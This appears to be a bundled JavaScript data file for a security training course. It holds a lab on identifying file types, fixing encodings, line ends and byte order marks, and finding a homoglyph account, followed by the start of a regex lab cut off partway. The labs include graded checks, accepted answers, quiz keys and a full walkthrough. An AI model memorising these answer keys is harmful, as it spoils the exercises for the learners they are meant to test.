import"./chunk.JYSITELL.js";var o={id:"27-text",number:27,title:"Text and data wrangling",tagline:"Turn a million lines of noise into one clear answer.",skills:["Regular expressions","grep","sed","awk","jq","CSV","Time zones","Timelines","Big files","Masking"],summary:"Security work is mostly reading other people's text. You learn to look at unknown data, search it, cut it, count it and reshape it, with the tools that exist on every server. At the end you rebuild a whole incident from five logs that do not agree on anything.",qc:[19,18,18,14,9,9,5],labs:[{schema_version:1,id:"01-unknown-data",title:"Look at unknown data",summary:"Seven systems sent you seven files. Find out what each one really is, repair the encodings and line ends, and catch a login name that only looks right.",track:"core",difficulty:"beginner",estimated_minutes:50,tags:["linux","encoding","files","utf-8"],objectives:["Find out what is in a file without guessing","Recognise and convert UTF-16, Windows-1252 and a BOM","Repair Windows line ends","Find characters that cannot be seen"],standards:{mitre_attack:["T1036"],nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["inbox"],start:"/home/learner/inbox",apps:["terminal","files","hex","editor","guide"],open:["terminal"],banner:!1,notify:{title:"From: ops",body:"Seven exports from the yard systems are in ~/inbox. Every tool chokes on at least one of them. Can you find out why? Please keep the originals.",icon:"report"}},checks:[{id:"kinds",title:"Ask the computer what all the files are. One of them is not text at all. Which one?",type:"answer_submitted",prompt:"File name",accept:["camera.dat","inbox/camera.dat","camera"],see:{t:"Look first",id:"s-look-first"},near:[{k:"ans",v:"alarm.txt",html:"This is text, only in UTF-16. Look for the file that <code>file</code> does not call text."},{k:"ans",v:"visitors.csv",html:"This is text in an old encoding. Look for the one that is compressed."},{k:"cmd",re:"^ls",fl:"",html:"<code>ls</code> shows names and sizes. <code>file *</code> shows what is inside."}],hints:["You are in the folder <code>~/inbox</code>. The command is called like the thing that it examines.","<code>file *</code> examines everything in this folder. Look for the one that does not contain the word text.","<code>file *</code> says &quot;gzip compressed data&quot; for <strong>camera.dat</strong>."],learnHtml:"Names lie, bytes do not. <code>file</code> looks at the content and tells you what it is. Do this first with everything you receive, so that you do not waste time on a tool that cannot read the file.",answer:{v:"camera.dat"},titleHtml:"Ask the computer what all the files are. One of them is not text at all. Which one?"},{id:"count",title:"How many lines does `door.log` have?",type:"answer_submitted",prompt:"Number of lines",accept:["404"],see:{t:"Look first",id:"s-look-first"},near:[{k:"cmd",re:"^cat .*door",fl:"",html:"Counting by eye takes too long. Try <code>wc -l door.log</code>."}],hints:["One small command counts lines, words and bytes.","<code>wc</code> with the option for lines, and the name of the file.","<code>wc -l door.log</code> prints <strong>404</strong>."],learnHtml:"A size in lines tells you which tool fits. A few hundred lines you can read, a few million you can only query.",answer:{v:"404"},titleHtml:"How many lines does <code>door.log</code> have?"},{id:"ends",title:"Look at the beginning and the end of `door.log`. When was the last event?",detail:"Date and time, as they stand in the file.",type:"answer_submitted",prompt:"Date and time",accept:["2026-11-18 08:59:32"],see:{t:"Look first",id:"s-look-first"},near:[{k:"cmd",re:"^head",fl:"",html:"That is the beginning. For the end, use <code>tail</code>."}],hints:["Two commands: one shows the top, the other one the bottom.","<code>head -n 3 door.log</code> and <code>tail -n 3 door.log</code>.","<code>tail -n 1 door.log</code>. Copy the date and the time at the start of that line. The answer is <strong>2026-11-18 08:59:32</strong>."],learnHtml:"The first and the last line show which time a log covers. If the end is missing, your search will find nothing there, and you would believe that nothing happened.",answer:{v:"2026-11-18 08:59:32"},titleHtml:"Look at the beginning and the end of <code>door.log</code>. When was the last event?",detailHtml:"Date and time, as they stand in the file."},{id:"open",title:"`camera.dat` is packed. Read it without unpacking it. At what time did somebody tamper with a camera?",type:"answer_submitted",prompt:"Time, HH:MM:SS",accept:["00:58:12","2026-11-18T00:58:12"],see:{t:"Packed files",id:"s-packed-files"},near:[{k:"cmd",re:"^cat .*camera",fl:"",html:"These are the packed bytes. Use <code>zcat</code> instead of <code>cat</code>."},{k:"cmd",re:"^(gunzip|gzip -d) .*camera",fl:"",html:"gzip wants the ending .gz. You do not need to unpack it: <code>zcat camera.dat | grep tamper</code>."}],hints:["<code>cat</code> for packed files is called <code>zcat</code>.","Send its output to <code>grep</code>, and search for the word tamper.","<code>zcat camera.dat | grep tamper</code> shows one line, at <strong>00:58:12</strong>."],learnHtml:"Old logs are packed to save space. <code>zcat</code> prints the content, and a pipe hands it to <code>grep</code>. Nothing is unpacked on the disk, and the original stays untouched.",answer:{v:"00:58:12"},titleHtml:"<code>camera.dat</code> is packed. Read it without unpacking it. At what time did somebody tamper with a camera?"},{id:"crlf",title:"One file has Windows line ends, and a script reads `05:30` as `05:30` plus something invisible. Make them visible",detail:"Show the hidden characters of `gates.txt`.",type:"simulated_state",condition:"printed(/05:30\\^M/) || said(/^sed /, /05:30\\\\r\\$/) || said(/^(od|xxd|hexdump) .*gates/, /\\\\r|0d ?0a/)",see:{t:"Make the invisible visible",id:"s-make-the-invisible-visible"},near:[{k:"cmd",re:"^cat gates",fl:"",html:"Looks fine, does it not? Add <code>-A</code> to see what hides at the end of each line."},{k:"cmd",re:"^cat -E",fl:"",html:"With <code>-E</code> you see the ends. <code>-A</code> also shows tabs and other hidden characters."}],hints:["You need an option of <code>cat</code> that shows all characters.","It is a capital A.","<code>cat -A gates.txt</code>. The <code>^M</code> in front of each <code>$</code> is the carriage return."],learnHtml:"Windows ends each line with two characters, Linux with one. The extra one, a carriage return, sticks to the last word. You cannot see it with <code>cat</code>, but <code>cat -A</code> prints it as <code>^M</code>.",answer:{cmds:["cat -A gates.txt"]},titleHtml:"One file has Windows line ends, and a script reads <code>05:30</code> as <code>05:30</code> plus something invisible. Make them visible",detailHtml:"Show the hidden characters of <code>gates.txt</code>."},{id:"unix",title:"Repair it: write a version with Unix line ends to `~/clean/gates.txt`",detail:"Make the folder `~/clean` first. The original stays as it is.",type:"simulated_state",condition:"has(/home/learner/clean/gates.txt, /^gate-1 open 05:30\\n[\\s\\S]*office open 08:00\\n$/) && !has(/home/learner/clean/gates.txt, /\\r/)",see:{t:"Line ends",id:"s-line-ends"},near:[{k:"if",cond:"!has(/home/learner/inbox/gates.txt, /\\r/)",html:"You changed the original. That is fine here, but the task wants a copy too: <code>cp gates.txt ~/clean/</code>."},{k:"if",cond:"has(/home/learner/clean/gates.txt, /\\r/)",html:"The copy still has the carriage returns. Convert it: <code>dos2unix -n gates.txt ~/clean/gates.txt</code>."},{k:"cmd",re:"dos2unix -n \\S+$",fl:"",html:"<code>-n</code> wants two names, the old file and the new one."}],hints:["First <code>mkdir ~/clean</code>. Then convert the file into this folder.","<code>dos2unix -n</code> needs two names: the old file and the new one.","<code>mkdir -p ~/clean</code>, then <code>dos2unix -n gates.txt ~/clean/gates.txt</code>."],learnHtml:"Now remove the carriage returns, but do not touch the original. <code>dos2unix -n</code> reads one file and writes another one. <code>tr -d &#39;\\r&#39;</code> does the same on a system without that tool.",answer:{cmds:["mkdir -p ~/clean","dos2unix -n gates.txt ~/clean/gates.txt"]},titleHtml:"Repair it: write a version with Unix line ends to <code>~/clean/gates.txt</code>",detailHtml:"Make the folder <code>~/clean</code> first. The original stays as it is."},{id:"utf16",title:"`grep ZONE alarm.txt` finds nothing, although you can see the word. Convert the file to UTF-8, as `~/clean/alarm.txt`",type:"simulated_state",condition:"has(/home/learner/clean/alarm.txt, /ZONE 7  SILENCED/)",see:{t:"Bytes and characters",id:"s-bytes-and-characters"},near:[{k:"if",cond:"!isdir(/home/learner/clean)",html:"The folder is missing. <code>mkdir ~/clean</code>."},{k:"if",cond:"exists(/home/learner/clean/alarm.txt) && !has(/home/learner/clean/alarm.txt, /ZONE 7/)",html:"The words are still torn apart. Did you write <code>-f UTF-16</code>?"},{k:"cmd",re:"^iconv (?!.*>)",fl:"",html:"That prints the result on the screen. Send it into a file with <code>&gt; ~/clean/alarm.txt</code>."}],hints:["The tool is <code>iconv</code>. It wants to know from which encoding, and to which one.","<code>-f</code> stands for from, <code>-t</code> for to. <code>file alarm.txt</code> tells you the first one.","<code>iconv -f UTF-16 -t UTF-8 alarm.txt &gt; ~/clean/alarm.txt</code>."],learnHtml:"In UTF-16, each letter has two bytes, and for English text every second one is zero. grep searches for Z, O, N, E next to each other, and between them stand zeros. So convert first, search later.",answer:{cmds:["iconv -f UTF-16 -t UTF-8 alarm.txt > ~/clean/alarm.txt"]},titleHtml:"<code>grep ZONE alarm.txt</code> finds nothing, although you can see the word. Convert the file to UTF-8, as <code>~/clean/alarm.txt</code>"},{id:"code",title:"Now search it. Which code silenced the alarm?",type:"answer_submitted",prompt:"Code",accept:["0419"],see:{t:"Bytes and characters",id:"s-bytes-and-characters"},near:[{k:"ans",v:"419",html:"Copy it exactly. The zero in front belongs to the code."},{k:"cmd",re:"^grep .*(inbox\\/| )alarm\\.txt$",fl:"",html:"Search in the converted copy: <code>grep CODE ~/clean/alarm.txt</code>."}],hints:["Search in <code>~/clean/alarm.txt</code> for the word CODE.","<code>grep CODE ~/clean/alarm.txt</code>","The line ends in SILENCED BY CODE <strong>0419</strong>."],learnHtml:"Now it is normal text, and grep works. Always search in the converted copy.",answer:{v:"0419"},titleHtml:"Now search it. Which code silenced the alarm?"},{id:"latin",title:"The visitor list shows black question marks. Convert it to UTF-8 as `~/clean/visitors.csv`, so that every name is right",type:"simulated_state",condition:"lines(/home/learner/clean/visitors.csv, 6) && has(/home/learner/clean/visitors.csv, /Renée Taylor[\\s\\S]*Noël Turner[\\s\\S]*Siân Morgan/)",see:{t:"Bytes and characters",id:"s-bytes-and-characters"},near:[{k:"if",cond:"exists(/home/learner/clean/visitors.csv) && !has(/home/learner/clean/visitors.csv, /Renée/)",html:"Look at the names in your new file. They are not right yet. Try <code>-f WINDOWS-1252</code>."},{k:"cmd",re:"iconv .*-t (WINDOWS-1252|LATIN1)",fl:"i",html:"You mixed up from and to. <code>-f</code> is what the file is now, <code>-t</code> is what you want."}],hints:["The same tool as before, only another name after <code>-f</code>.","For files from Windows: <code>WINDOWS-1252</code>.","<code>iconv -f WINDOWS-1252 -t UTF-8 visitors.csv &gt; ~/clean/visitors.csv</code>."],learnHtml:"A black question mark means: this byte is not valid UTF-8. <code>file</code> says ISO-8859, and the file comes from a Windows program, so Windows-1252 is a good guess. If the names look right afterwards, the guess was right.",answer:{cmds:["iconv -f WINDOWS-1252 -t UTF-8 visitors.csv > ~/clean/visitors.csv","cat ~/clean/visitors.csv"]},titleHtml:"The visitor list shows black question marks. Convert it to UTF-8 as <code>~/clean/visitors.csv</code>, so that every name is right"},{id:"bom",title:"`grep '^id' staff.csv` finds nothing, although the first line starts with id. Which three bytes stand before it?",detail:"In hexadecimal, for example `4a 4b 4c`.",type:"answer_submitted",prompt:"Three bytes",accept:["ef bb bf","efbbbf","efbb bf","0xef 0xbb 0xbf"],see:{t:"The byte order mark",id:"s-the-byte-order-mark"},near:[{k:"ans",v:"69 64 2c",html:"These are the letters id and a comma. Something stands before them."},{k:"cmd",re:"^head -n",fl:"",html:"<code>-n</code> counts lines. For bytes, use <code>-c 3</code>, and send them to <code>xxd</code>."}],hints:["<code>file staff.csv</code> already gives you a clue. Now look at the bytes themselves.","<code>head -c 3</code> takes the first three bytes. Send them to <code>xxd</code>.","<code>head -c 3 staff.csv | xxd</code> shows <strong>ef bb bf</strong>."],learnHtml:"Some Windows programs mark UTF-8 files with three invisible bytes at the start. For a program, the first column is then not called <code>id</code>. This is a classic reason for &quot;column not found&quot;.",answer:{v:"ef bb bf"},titleHtml:"<code>grep &#39;^id&#39; staff.csv</code> finds nothing, although the first line starts with id. Which three bytes stand before it?",detailHtml:"In hexadecimal, for example <code>4a 4b 4c</code>."},{id:"nobom",title:"Write the staff list without these three bytes to `~/clean/staff.csv`",type:"simulated_state",condition:"has(/home/learner/clean/staff.csv, /^id,login,name,site\\n101,mary/)",see:{t:"The byte order mark",id:"s-the-byte-order-mark"},near:[{k:"if",cond:"has(/home/learner/clean/staff.csv, /^\\ufeff/)",html:"The three bytes are still there. A plain copy keeps them."},{k:"if",cond:"has(/home/learner/clean/staff.csv, /^(d|,|login)/)",html:"You cut off too much. Start at byte 4: <code>tail -c +4</code>."},{k:"if",cond:"has(/home/learner/clean/staff.csv, /^101/)",html:"Now the whole header is gone. Remove only three bytes, not a line."}],hints:["Skip the first three bytes and write the rest to a new file.","<code>tail -c +4</code> starts at byte number 4.","<code>tail -c +4 staff.csv &gt; ~/clean/staff.csv</code>. Then test it: <code>grep &#39;^id&#39; ~/clean/staff.csv</code>."],learnHtml:"You know that exactly three bytes are too many. <code>tail -c +4</code> prints everything from byte 4 on. <code>sed</code> and <code>dos2unix</code> can do it too.",answer:{cmds:["tail -c +4 staff.csv > ~/clean/staff.csv"]},titleHtml:"Write the staff list without these three bytes to <code>~/clean/staff.csv</code>"},{id:"twin",title:"The staff list has two accounts for Mary Oakley. One of the login names contains a letter that is not a normal a. What is the id of that account?",type:"answer_submitted",prompt:"Id",accept:["108"],see:{t:"Letters that lie",id:"s-letters-that-lie"},near:[{k:"ans",v:"101",html:"That is the real Mary. The other one has the strange letter."},{k:"ans",v:"9",html:"That is the number of the line. The id stands behind it."},{k:"cmd",re:"^grep (-\\w+ )*mary",fl:"",html:"This finds only the real one, because you typed a normal a. Search for characters that are <strong>not</strong> ASCII."}],hints:["Search the staff list for characters that are not ASCII. The lesson has the pattern.","<code>grep -nP &#39;[^\\x00-\\x7F]&#39; staff.csv</code>. Line 1 may also appear, because of the BOM.","<code>grep -nP &#39;[^\\x00-\\x7F]&#39; ~/clean/staff.csv</code> shows the account with the id <strong>108</strong>."],learnHtml:"Unicode has letters that look the same but are different characters. Whoever creates an account <code>mary</code> with a foreign a can hide behind the real Mary. A search for everything outside ASCII brings it to light.",answer:{v:"108"},titleHtml:"The staff list has two accounts for Mary Oakley. One of the login names contains a letter that is not a normal a. What is the id of that account?"},{id:"space",title:"`sort devices.txt | uniq -c` counts `harbour-guest` twice. What is different? Name the character at the end of some lines",type:"answer_submitted",prompt:"Character",accept:["space","a space","blank","trailing space","/^(a |one )?(trailing )?(white ?)?(spaces?|blanks?)( character)?$/"],see:{t:"Make the invisible visible",id:"s-make-the-invisible-visible"},near:[{k:"ans",v:"tab",html:"A tab would show as <code>^I</code>. Look again with <code>cat -A</code>."},{k:"ans",v:"$",html:"The <code>$</code> only marks the end of the line. What stands in front of it?"}],hints:["Look at the ends of the lines, as you did with gates.txt.","<code>cat -A devices.txt</code>. What stands between the last letter and the <code>$</code>?","There is a <strong>space</strong> before some of the <code>$</code> signs."],learnHtml:"For a computer, <code>harbour-guest</code> and <code>harbour-guest</code> plus a space are two different texts. Such spaces come from copying and from sloppy exports, and they spoil every count.",answer:{v:"space"},titleHtml:"<code>sort devices.txt | uniq -c</code> counts <code>harbour-guest</code> twice. What is different? Name the character at the end of some lines"},{id:"sep",title:"Which character separates the columns in `tracking.txt`?",type:"answer_submitted",prompt:"Character",accept:["tab","a tab","tabs","\\t","^I","tabulator","/^(a |the )?tab(ulator)?( character| key)?$/"],see:{t:"Make the invisible visible",id:"s-make-the-invisible-visible"},near:[{k:"ans",v:"space",html:"A space would show as a space. Look with <code>cat -A tracking.txt</code>."},{k:"ans",v:"comma",html:"There is no comma in this file. Look with <code>cat -A tracking.txt</code>."}],hints:["The same option of <code>cat</code> shows it.","<code>cat -A tracking.txt</code> shows <code>^I</code> between the columns.","<code>^I</code> is a <strong>tab</strong>."],learnHtml:"Before you cut columns, you must know what stands between them. Several spaces and a tab look the same on the screen, but not for <code>cut</code> or a spreadsheet.",answer:{v:"tab"},titleHtml:"Which character separates the columns in <code>tracking.txt</code>?"}],flags:[],quiz:[{id:"q1",prompt:"A file is called `report.txt`. What does the ending `.txt` prove?",options:["That it holds text and can be opened in any editor","That it was written in UTF-8, as text files are","That it is safe, because text cannot do harm","Nothing. Only the content counts"],correct:3,explanation:"A name is only a label that anybody can change. `file` reads the first bytes.",promptHtml:"A file is called <code>report.txt</code>. What does the ending <code>.txt</code> prove?",optionsHtml:["That it holds text and can be opened in any editor","That it was written in UTF-8, as text files are","That it is safe, because text cannot do harm","Nothing. Only the content counts"],explHtml:"A name is only a label that anybody can change. <code>file</code> reads the first bytes."},{id:"q2",prompt:"`file` says: ASCII text, with CRLF line terminators. What does that mean?",options:["Lines end in two characters, as on Windows","The file is compressed and needs `zcat`","The file is damaged and has to be copied once more","The file has no line ends at all, only one long line"],correct:0,explanation:"Unix uses only the line feed. The extra `\\r` sticks to the last field of each line and breaks comparisons.",promptHtml:"<code>file</code> says: ASCII text, with CRLF line terminators. What does that mean?",optionsHtml:["Lines end in two characters, as on Windows","The file is compressed and needs <code>zcat</code>","The file is damaged and has to be copied once more","The file has no line ends at all, only one long line"],explHtml:"Unix uses only the line feed. The extra <code>\\r</code> sticks to the last field of each line and breaks comparisons."},{id:"q3",prompt:"You see `Renée` as `RenÃ©e`. What went wrong?",options:["Somebody typed the name wrongly on a foreign keyboard","UTF-8 was read as if it were Windows-1252","The file is damaged, and the letter is lost","The font has no accents"],correct:1,explanation:"The letter é is two bytes in UTF-8: c3 a9. Read one by one in Windows-1252, they are Ã and ©.",promptHtml:"You see <code>Renée</code> as <code>RenÃ©e</code>. What went wrong?",optionsHtml:["Somebody typed the name wrongly on a foreign keyboard","UTF-8 was read as if it were Windows-1252","The file is damaged, and the letter is lost","The font has no accents"],explHtml:"The letter é is two bytes in UTF-8: c3 a9. Read one by one in Windows-1252, they are Ã and ©."},{id:"q4",prompt:"Two login names look exactly the same, but the system has two accounts. What could it be?",options:["The export writes the first person twice","One has a letter from another alphabet that looks the same","One name is written in capital letters","The screen draws wide letters twice"],correct:1,explanation:"This trick is called a homoglyph. Search for characters outside ASCII with `grep -P '[^\\x00-\\x7F]'`.",promptHtml:"Two login names look exactly the same, but the system has two accounts. What could it be?",optionsHtml:["The export writes the first person twice","One has a letter from another alphabet that looks the same","One name is written in capital letters","The screen draws wide letters twice"],explHtml:"This trick is called a homoglyph. Search for characters outside ASCII with <code>grep -P &#39;[^\\x00-\\x7F]&#39;</code>."},{id:"q5",prompt:"Why do you write the repaired file to a new place?",options:["Linux does not allow changes to files from Windows","A new file can be read faster than a changed one","The original is evidence, and your guess may be wrong","The converted file is smaller, so you save space"],correct:2,explanation:"A wrong conversion loses information. With the original you can always start again.",promptHtml:"Why do you write the repaired file to a new place?",optionsHtml:["Linux does not allow changes to files from Windows","A new file can be read faster than a changed one","The original is evidence, and your guess may be wrong","The converted file is smaller, so you save space"],explHtml:"A wrong conversion loses information. With the original you can always start again."}],groups:[{title:"What is it?",checks:["kinds","count","ends","open"]},{title:"Line ends and encodings",checks:["crlf","unix","utf16","code","latin"]},{title:"What nobody sees",checks:["bom","nobom","twin","space","sep"]}],walk:`<ol>
<li><code>file *</code>: camera.dat is gzip data</li>
<li><code>wc -l door.log</code></li>
<li><code>head -n 3 door.log</code>, <code>tail -n 1 door.log</code></li>
<li><code>zcat camera.dat | grep tamper</code></li>
<li><code>cat -A gates.txt</code></li>
<li><code>mkdir ~/clean</code>, then <code>dos2unix -n gates.txt ~/clean/gates.txt</code></li>
<li><code>iconv -f UTF-16 -t UTF-8 alarm.txt &gt; ~/clean/alarm.txt</code></li>
<li><code>grep CODE ~/clean/alarm.txt</code></li>
<li><code>iconv -f WINDOWS-1252 -t UTF-8 visitors.csv &gt; ~/clean/visitors.csv</code></li>
<li><code>head -c 3 staff.csv | xxd</code>: ef bb bf</li>
<li><code>tail -c +4 staff.csv &gt; ~/clean/staff.csv</code></li>
<li><code>grep -nP &#39;[^\\x00-\\x7F]&#39; staff.csv</code></li>
<li><code>cat -A devices.txt</code></li>
<li><code>cat -A tracking.txt</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to find out what a file is before you use it</li>
<li>What an encoding is, and how to change it</li>
<li>Why a file from Windows breaks a script on Linux</li>
<li>How to find characters that nobody can see</li>
</ul>
<h2 id="s-look-first">Look first</h2>
<p>You will often get files that somebody else exported. Do not open them in an editor and do not trust the name. Ask four questions, in this order:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>What is it?</td>
<td><code>file name</code></td>
</tr>
<tr>
<td>How big is it?</td>
<td><code>ls -lh name</code>, <code>wc -l name</code></td>
</tr>
<tr>
<td>How does it start?</td>
<td><code>head name</code></td>
</tr>
<tr>
<td>How does it end?</td>
<td><code>tail name</code></td>
</tr>
</tbody></table></div>
<p><code>file</code> reads the first bytes of the content. Many formats start with a fixed mark, a <strong>magic number</strong>: a gzip file starts with <code>1f 8b</code>, a PDF with <code>%PDF</code>. The ending of the name plays no role.</p>
<p><code>wc -l</code> counts line ends. <code>wc -l &lt; name</code> prints only the number, without the name. <code>head -n 5</code> and <code>tail -n 5</code> show five lines. <code>tail -n +2</code> shows everything from line 2 on, so it skips a header.</p>
<p>If the end of a log is cut in the middle of a line, or the last date is a week old, you know that something is missing.</p>
<h2 id="s-packed-files">Packed files</h2>
<p>Logs are often packed with <strong>gzip</strong>. You do not have to unpack them to read them:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>zcat file.gz</code></td>
<td>Print the content</td>
</tr>
<tr>
<td><code>zcat file | grep word</code></td>
<td>Search in it</td>
</tr>
<tr>
<td><code>zgrep word file.gz</code></td>
<td>The same in one step</td>
</tr>
<tr>
<td><code>zless file.gz</code></td>
<td>Read page by page (not in this lab)</td>
</tr>
</tbody></table></div>
<p>On some systems, <code>zcat</code> wants the ending <code>.gz</code>. <code>gzip -dc &lt; file</code> always works.</p>
<h2 id="s-bytes-and-characters">Bytes and characters</h2>
<p>A file holds only bytes, numbers from 0 to 255. An <strong>encoding</strong> is the table that says which bytes mean which character.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Encoding</th>
<th>é is</th>
<th>Where you meet it</th>
</tr>
</thead>
<tbody><tr>
<td>ASCII</td>
<td>not possible</td>
<td>The oldest one: 128 characters, English only</td>
</tr>
<tr>
<td>UTF-8</td>
<td><code>c3 a9</code></td>
<td>Almost everywhere today. ASCII text is also valid UTF-8</td>
</tr>
<tr>
<td>Windows-1252</td>
<td><code>e9</code></td>
<td>Old exports from Windows and spreadsheets</td>
</tr>
<tr>
<td>ISO-8859-1 (Latin-1)</td>
<td><code>e9</code></td>
<td>Old Unix files. Almost the same as Windows-1252</td>
</tr>
<tr>
<td>UTF-16</td>
<td><code>e9 00</code></td>
<td>Exports from Windows tools. Two bytes for most characters</td>
</tr>
</tbody></table></div>
<p><code>file</code> cannot see the difference between ISO-8859-1 and Windows-1252. It says <code>ISO-8859 text</code>, or <code>Non-ISO extended-ASCII text</code>. For files from Windows, Windows-1252 is the better guess.</p>
<p>Typical signs of a wrong guess:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>You see</th>
<th>It is</th>
</tr>
</thead>
<tbody><tr>
<td><code>Ren�</code></td>
<td>Not UTF-8. The byte <code>e9</code> alone makes no sense there</td>
</tr>
<tr>
<td><code>RenÃ©</code></td>
<td>UTF-8 that was read as Windows-1252</td>
</tr>
<tr>
<td><code>A l a r m</code> with gaps, or <code>grep</code> finds nothing</td>
<td>UTF-16. Between the letters stand zero bytes</td>
</tr>
</tbody></table></div>
<p><code>iconv</code> converts from one to the other:</p>
<pre><code>iconv -f UTF-16 -t UTF-8 alarm.txt &gt; clean.txt
iconv -f WINDOWS-1252 -t UTF-8 old.csv &gt; new.csv
</code></pre>
<p><code>-f</code> means from, <code>-t</code> means to. If a byte does not fit, iconv stops with <code>illegal input sequence at position N</code>. That is good: it tells you that your guess was wrong.</p>
<h2 id="s-the-byte-order-mark">The byte order mark</h2>
<p>Some programs on Windows write three bytes at the start of a UTF-8 file: <code>ef bb bf</code>. This <strong>BOM</strong> (byte order mark) says &quot;this is UTF-8&quot;. You cannot see it, but it is there: the first column is then not called <code>id</code>, but BOM plus <code>id</code>.</p>
<pre><code>head -c 3 staff.csv | xxd          show the first three bytes
tail -c +4 staff.csv &gt; clean.csv   everything from byte 4 on
sed &#39;1s/^\\xEF\\xBB\\xBF//&#39; staff.csv &gt; clean.csv
</code></pre>
<p>UTF-16 files have a BOM too: <code>ff fe</code> or <code>fe ff</code>. It says which of the two bytes comes first.</p>
<h2 id="s-line-ends">Line ends</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>System</th>
<th>Line end</th>
<th>Name</th>
<th>Bytes</th>
</tr>
</thead>
<tbody><tr>
<td>Linux, macOS</td>
<td><code>\\n</code></td>
<td>LF, line feed</td>
<td><code>0a</code></td>
</tr>
<tr>
<td>Windows</td>
<td><code>\\r\\n</code></td>
<td>CRLF, carriage return and line feed</td>
<td><code>0d 0a</code></td>
</tr>
</tbody></table></div>
<p>On Linux, the <code>\\r</code> counts as a normal character at the end of the line. So <code>08:00</code> becomes <code>08:00\\r</code>. Comparisons fail, and the output looks strange, because <code>\\r</code> jumps back to the start of the line.</p>
<pre><code>dos2unix -n in.txt out.txt         with a tool
tr -d &#39;\\r&#39; &lt; in.txt &gt; out.txt      without one
sed &#39;s/\\r$//&#39; in.txt &gt; out.txt
</code></pre>
<p><code>dos2unix file</code> without <code>-n</code> changes the file itself. It also removes a UTF-8 BOM.</p>
<h2 id="s-make-the-invisible-visible">Make the invisible visible</h2>
<p><code>cat -A</code> shows what usually hides:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>You see</th>
<th>It is</th>
</tr>
</thead>
<tbody><tr>
<td><code>$</code></td>
<td>The end of the line</td>
</tr>
<tr>
<td><code>^I</code></td>
<td>A tab</td>
</tr>
<tr>
<td><code>^M</code></td>
<td>A carriage return</td>
</tr>
<tr>
<td><code>M-CM-)</code></td>
<td>Bytes above 127, here an é</td>
</tr>
<tr>
<td>a gap before <code>$</code></td>
<td>Spaces at the end</td>
</tr>
</tbody></table></div>
<p><code>od -c file</code> and <code>xxd file</code> show every byte. The Hex Viewer on the desktop does the same with a mouse.</p>
<h2 id="s-letters-that-lie">Letters that lie</h2>
<p>Unicode has more than 150,000 characters. Some look the same: the Latin <code>a</code> and the Cyrillic <code>а</code> are two different letters. Such twins are called <strong>homoglyphs</strong>. Attackers use them for web addresses, file names and accounts.</p>
<p>In a file that should be plain English, search for everything outside ASCII:</p>
<pre><code>grep -nP &#39;[^\\x00-\\x7F]&#39; staff.csv
</code></pre>
<p><code>-P</code> switches to Perl patterns, <code>-n</code> shows the line number. You learn to read such patterns in the next two labs.</p>
<h2 id="s-keep-the-original">Keep the original</h2>
<p>Write every repaired version to a new file or folder. A wrong guess can destroy data, and in an investigation the original is evidence. <code>sha256sum</code> before and after proves that you did not change it.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.unicode.org/faq/utf_bom.html" target="_blank" rel="noopener noreferrer">The Unicode FAQ on UTF-8, UTF-16 and the BOM</a></li>
<li><a href="https://www.gnu.org/software/coreutils/manual/html_node/Output-of-entire-files.html" target="_blank" rel="noopener noreferrer">GNU coreutils: output of entire files</a></li>
<li><a href="https://www.unicode.org/reports/tr39/" target="_blank" rel="noopener noreferrer">Unicode Technical Standard 39: security mechanisms</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"02-regex-first",title:"Regular expressions from zero",summary:"A pattern describes text instead of naming it. Build your first ten in a tester that shows every match while you type, then use them on the door log.",track:"core",difficulty:"beginner",estimated_minutes:50,tags:["regex","grep","linux"],objectives:["Read and write simple patterns","Use classes, anchors and quantifiers","Escape characters that mean something","Search a log with grep -E"],standards:{nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["door"],apps:["tester","terminal","files","guide"],open:["tester"],banner:!1,notify:{title:"From: Paige",body:"You will need patterns every day here. Start with the ten exercises in the Regex Tester. Then help me with ~/door.log, please.",icon:"report"},regexText:`2026-11-16 17:32:44 door=server-room badge=4431 result=DENIED
2026-11-16 17:33:11 door=server-room badge=4431 result=GRANTED
2026-11-16 17:41:02 door=gate-2 badge=7003 result=GRANTED
`,regex:[{id:"word",title:"1. Plain text",goal:"Most characters stand for themselves. Find every line with the word `DENIED`.",yes:["badge=4431 result=DENIED","DENIED at gate-1"],no:["badge=4431 result=GRANTED","result=denied","result=DENY"]},{id:"dot",title:"2. Any character",goal:"The gates have different numbers. A `.` stands for any one character. Match `gate-` and one character behind it.",yes:["door=gate-1","door=gate-2","door=gate-9 closed"],no:["door=gate","door=gate-","gate 1"]},{id:"set",title:"3. One of these",goal:"Only berths 1 to 4 belong to us. Use `[...]` to match `berth-` with a digit from 1 to 4.",yes:["berth-1","berth-3 busy","berth-4"],no:["berth-5","berth-9","berth-x","berth-"]},{id:"neg",title:"4. Anything but",goal:"A badge number should hold digits only. Find the lines that contain a character that is **not** a digit.",yes:["44l7","4417 ","77-3","x"],no:["4417","7003","0"]},{id:"esc",title:"5. A real dot",goal:"Find the address `10.20.4.17`, and nothing that only looks similar. Outside of `[ ]`, a dot means any character, so take away its power with `\\`.",yes:["from 10.20.4.17 port 22","10.20.4.17"],no:["from 10.20.4317 port 22","10-20-4-17","10.20.44.17"]},{id:"start",title:"6. At the start",goal:"Find lines that **begin** with `ERROR`.",yes:["ERROR disk full","ERROR"],no:["no ERROR here","2 ERRORS"," ERROR with a space in front"]},{id:"end",title:"7. At the end",goal:"Find file names that **end** with `.exe`. Mind the dot.",yes:["invoice.pdf.exe","setup.exe"],no:["setup.exe.txt","about-exe","myexe"]},{id:"plus",title:"8. One or more",goal:"Match `badge=` and the whole number behind it. The numbers have different lengths, but at least one digit.",yes:[{t:"badge=4417",m:"badge=4417"},{t:"badge=7 name=x",m:"badge=7"},{t:"badge=100233",m:"badge=100233"}],no:["badge=","badge=none","badge"]},{id:"opt",title:"9. Maybe",goal:"Match `http://` and `https://` with one pattern. `?` makes 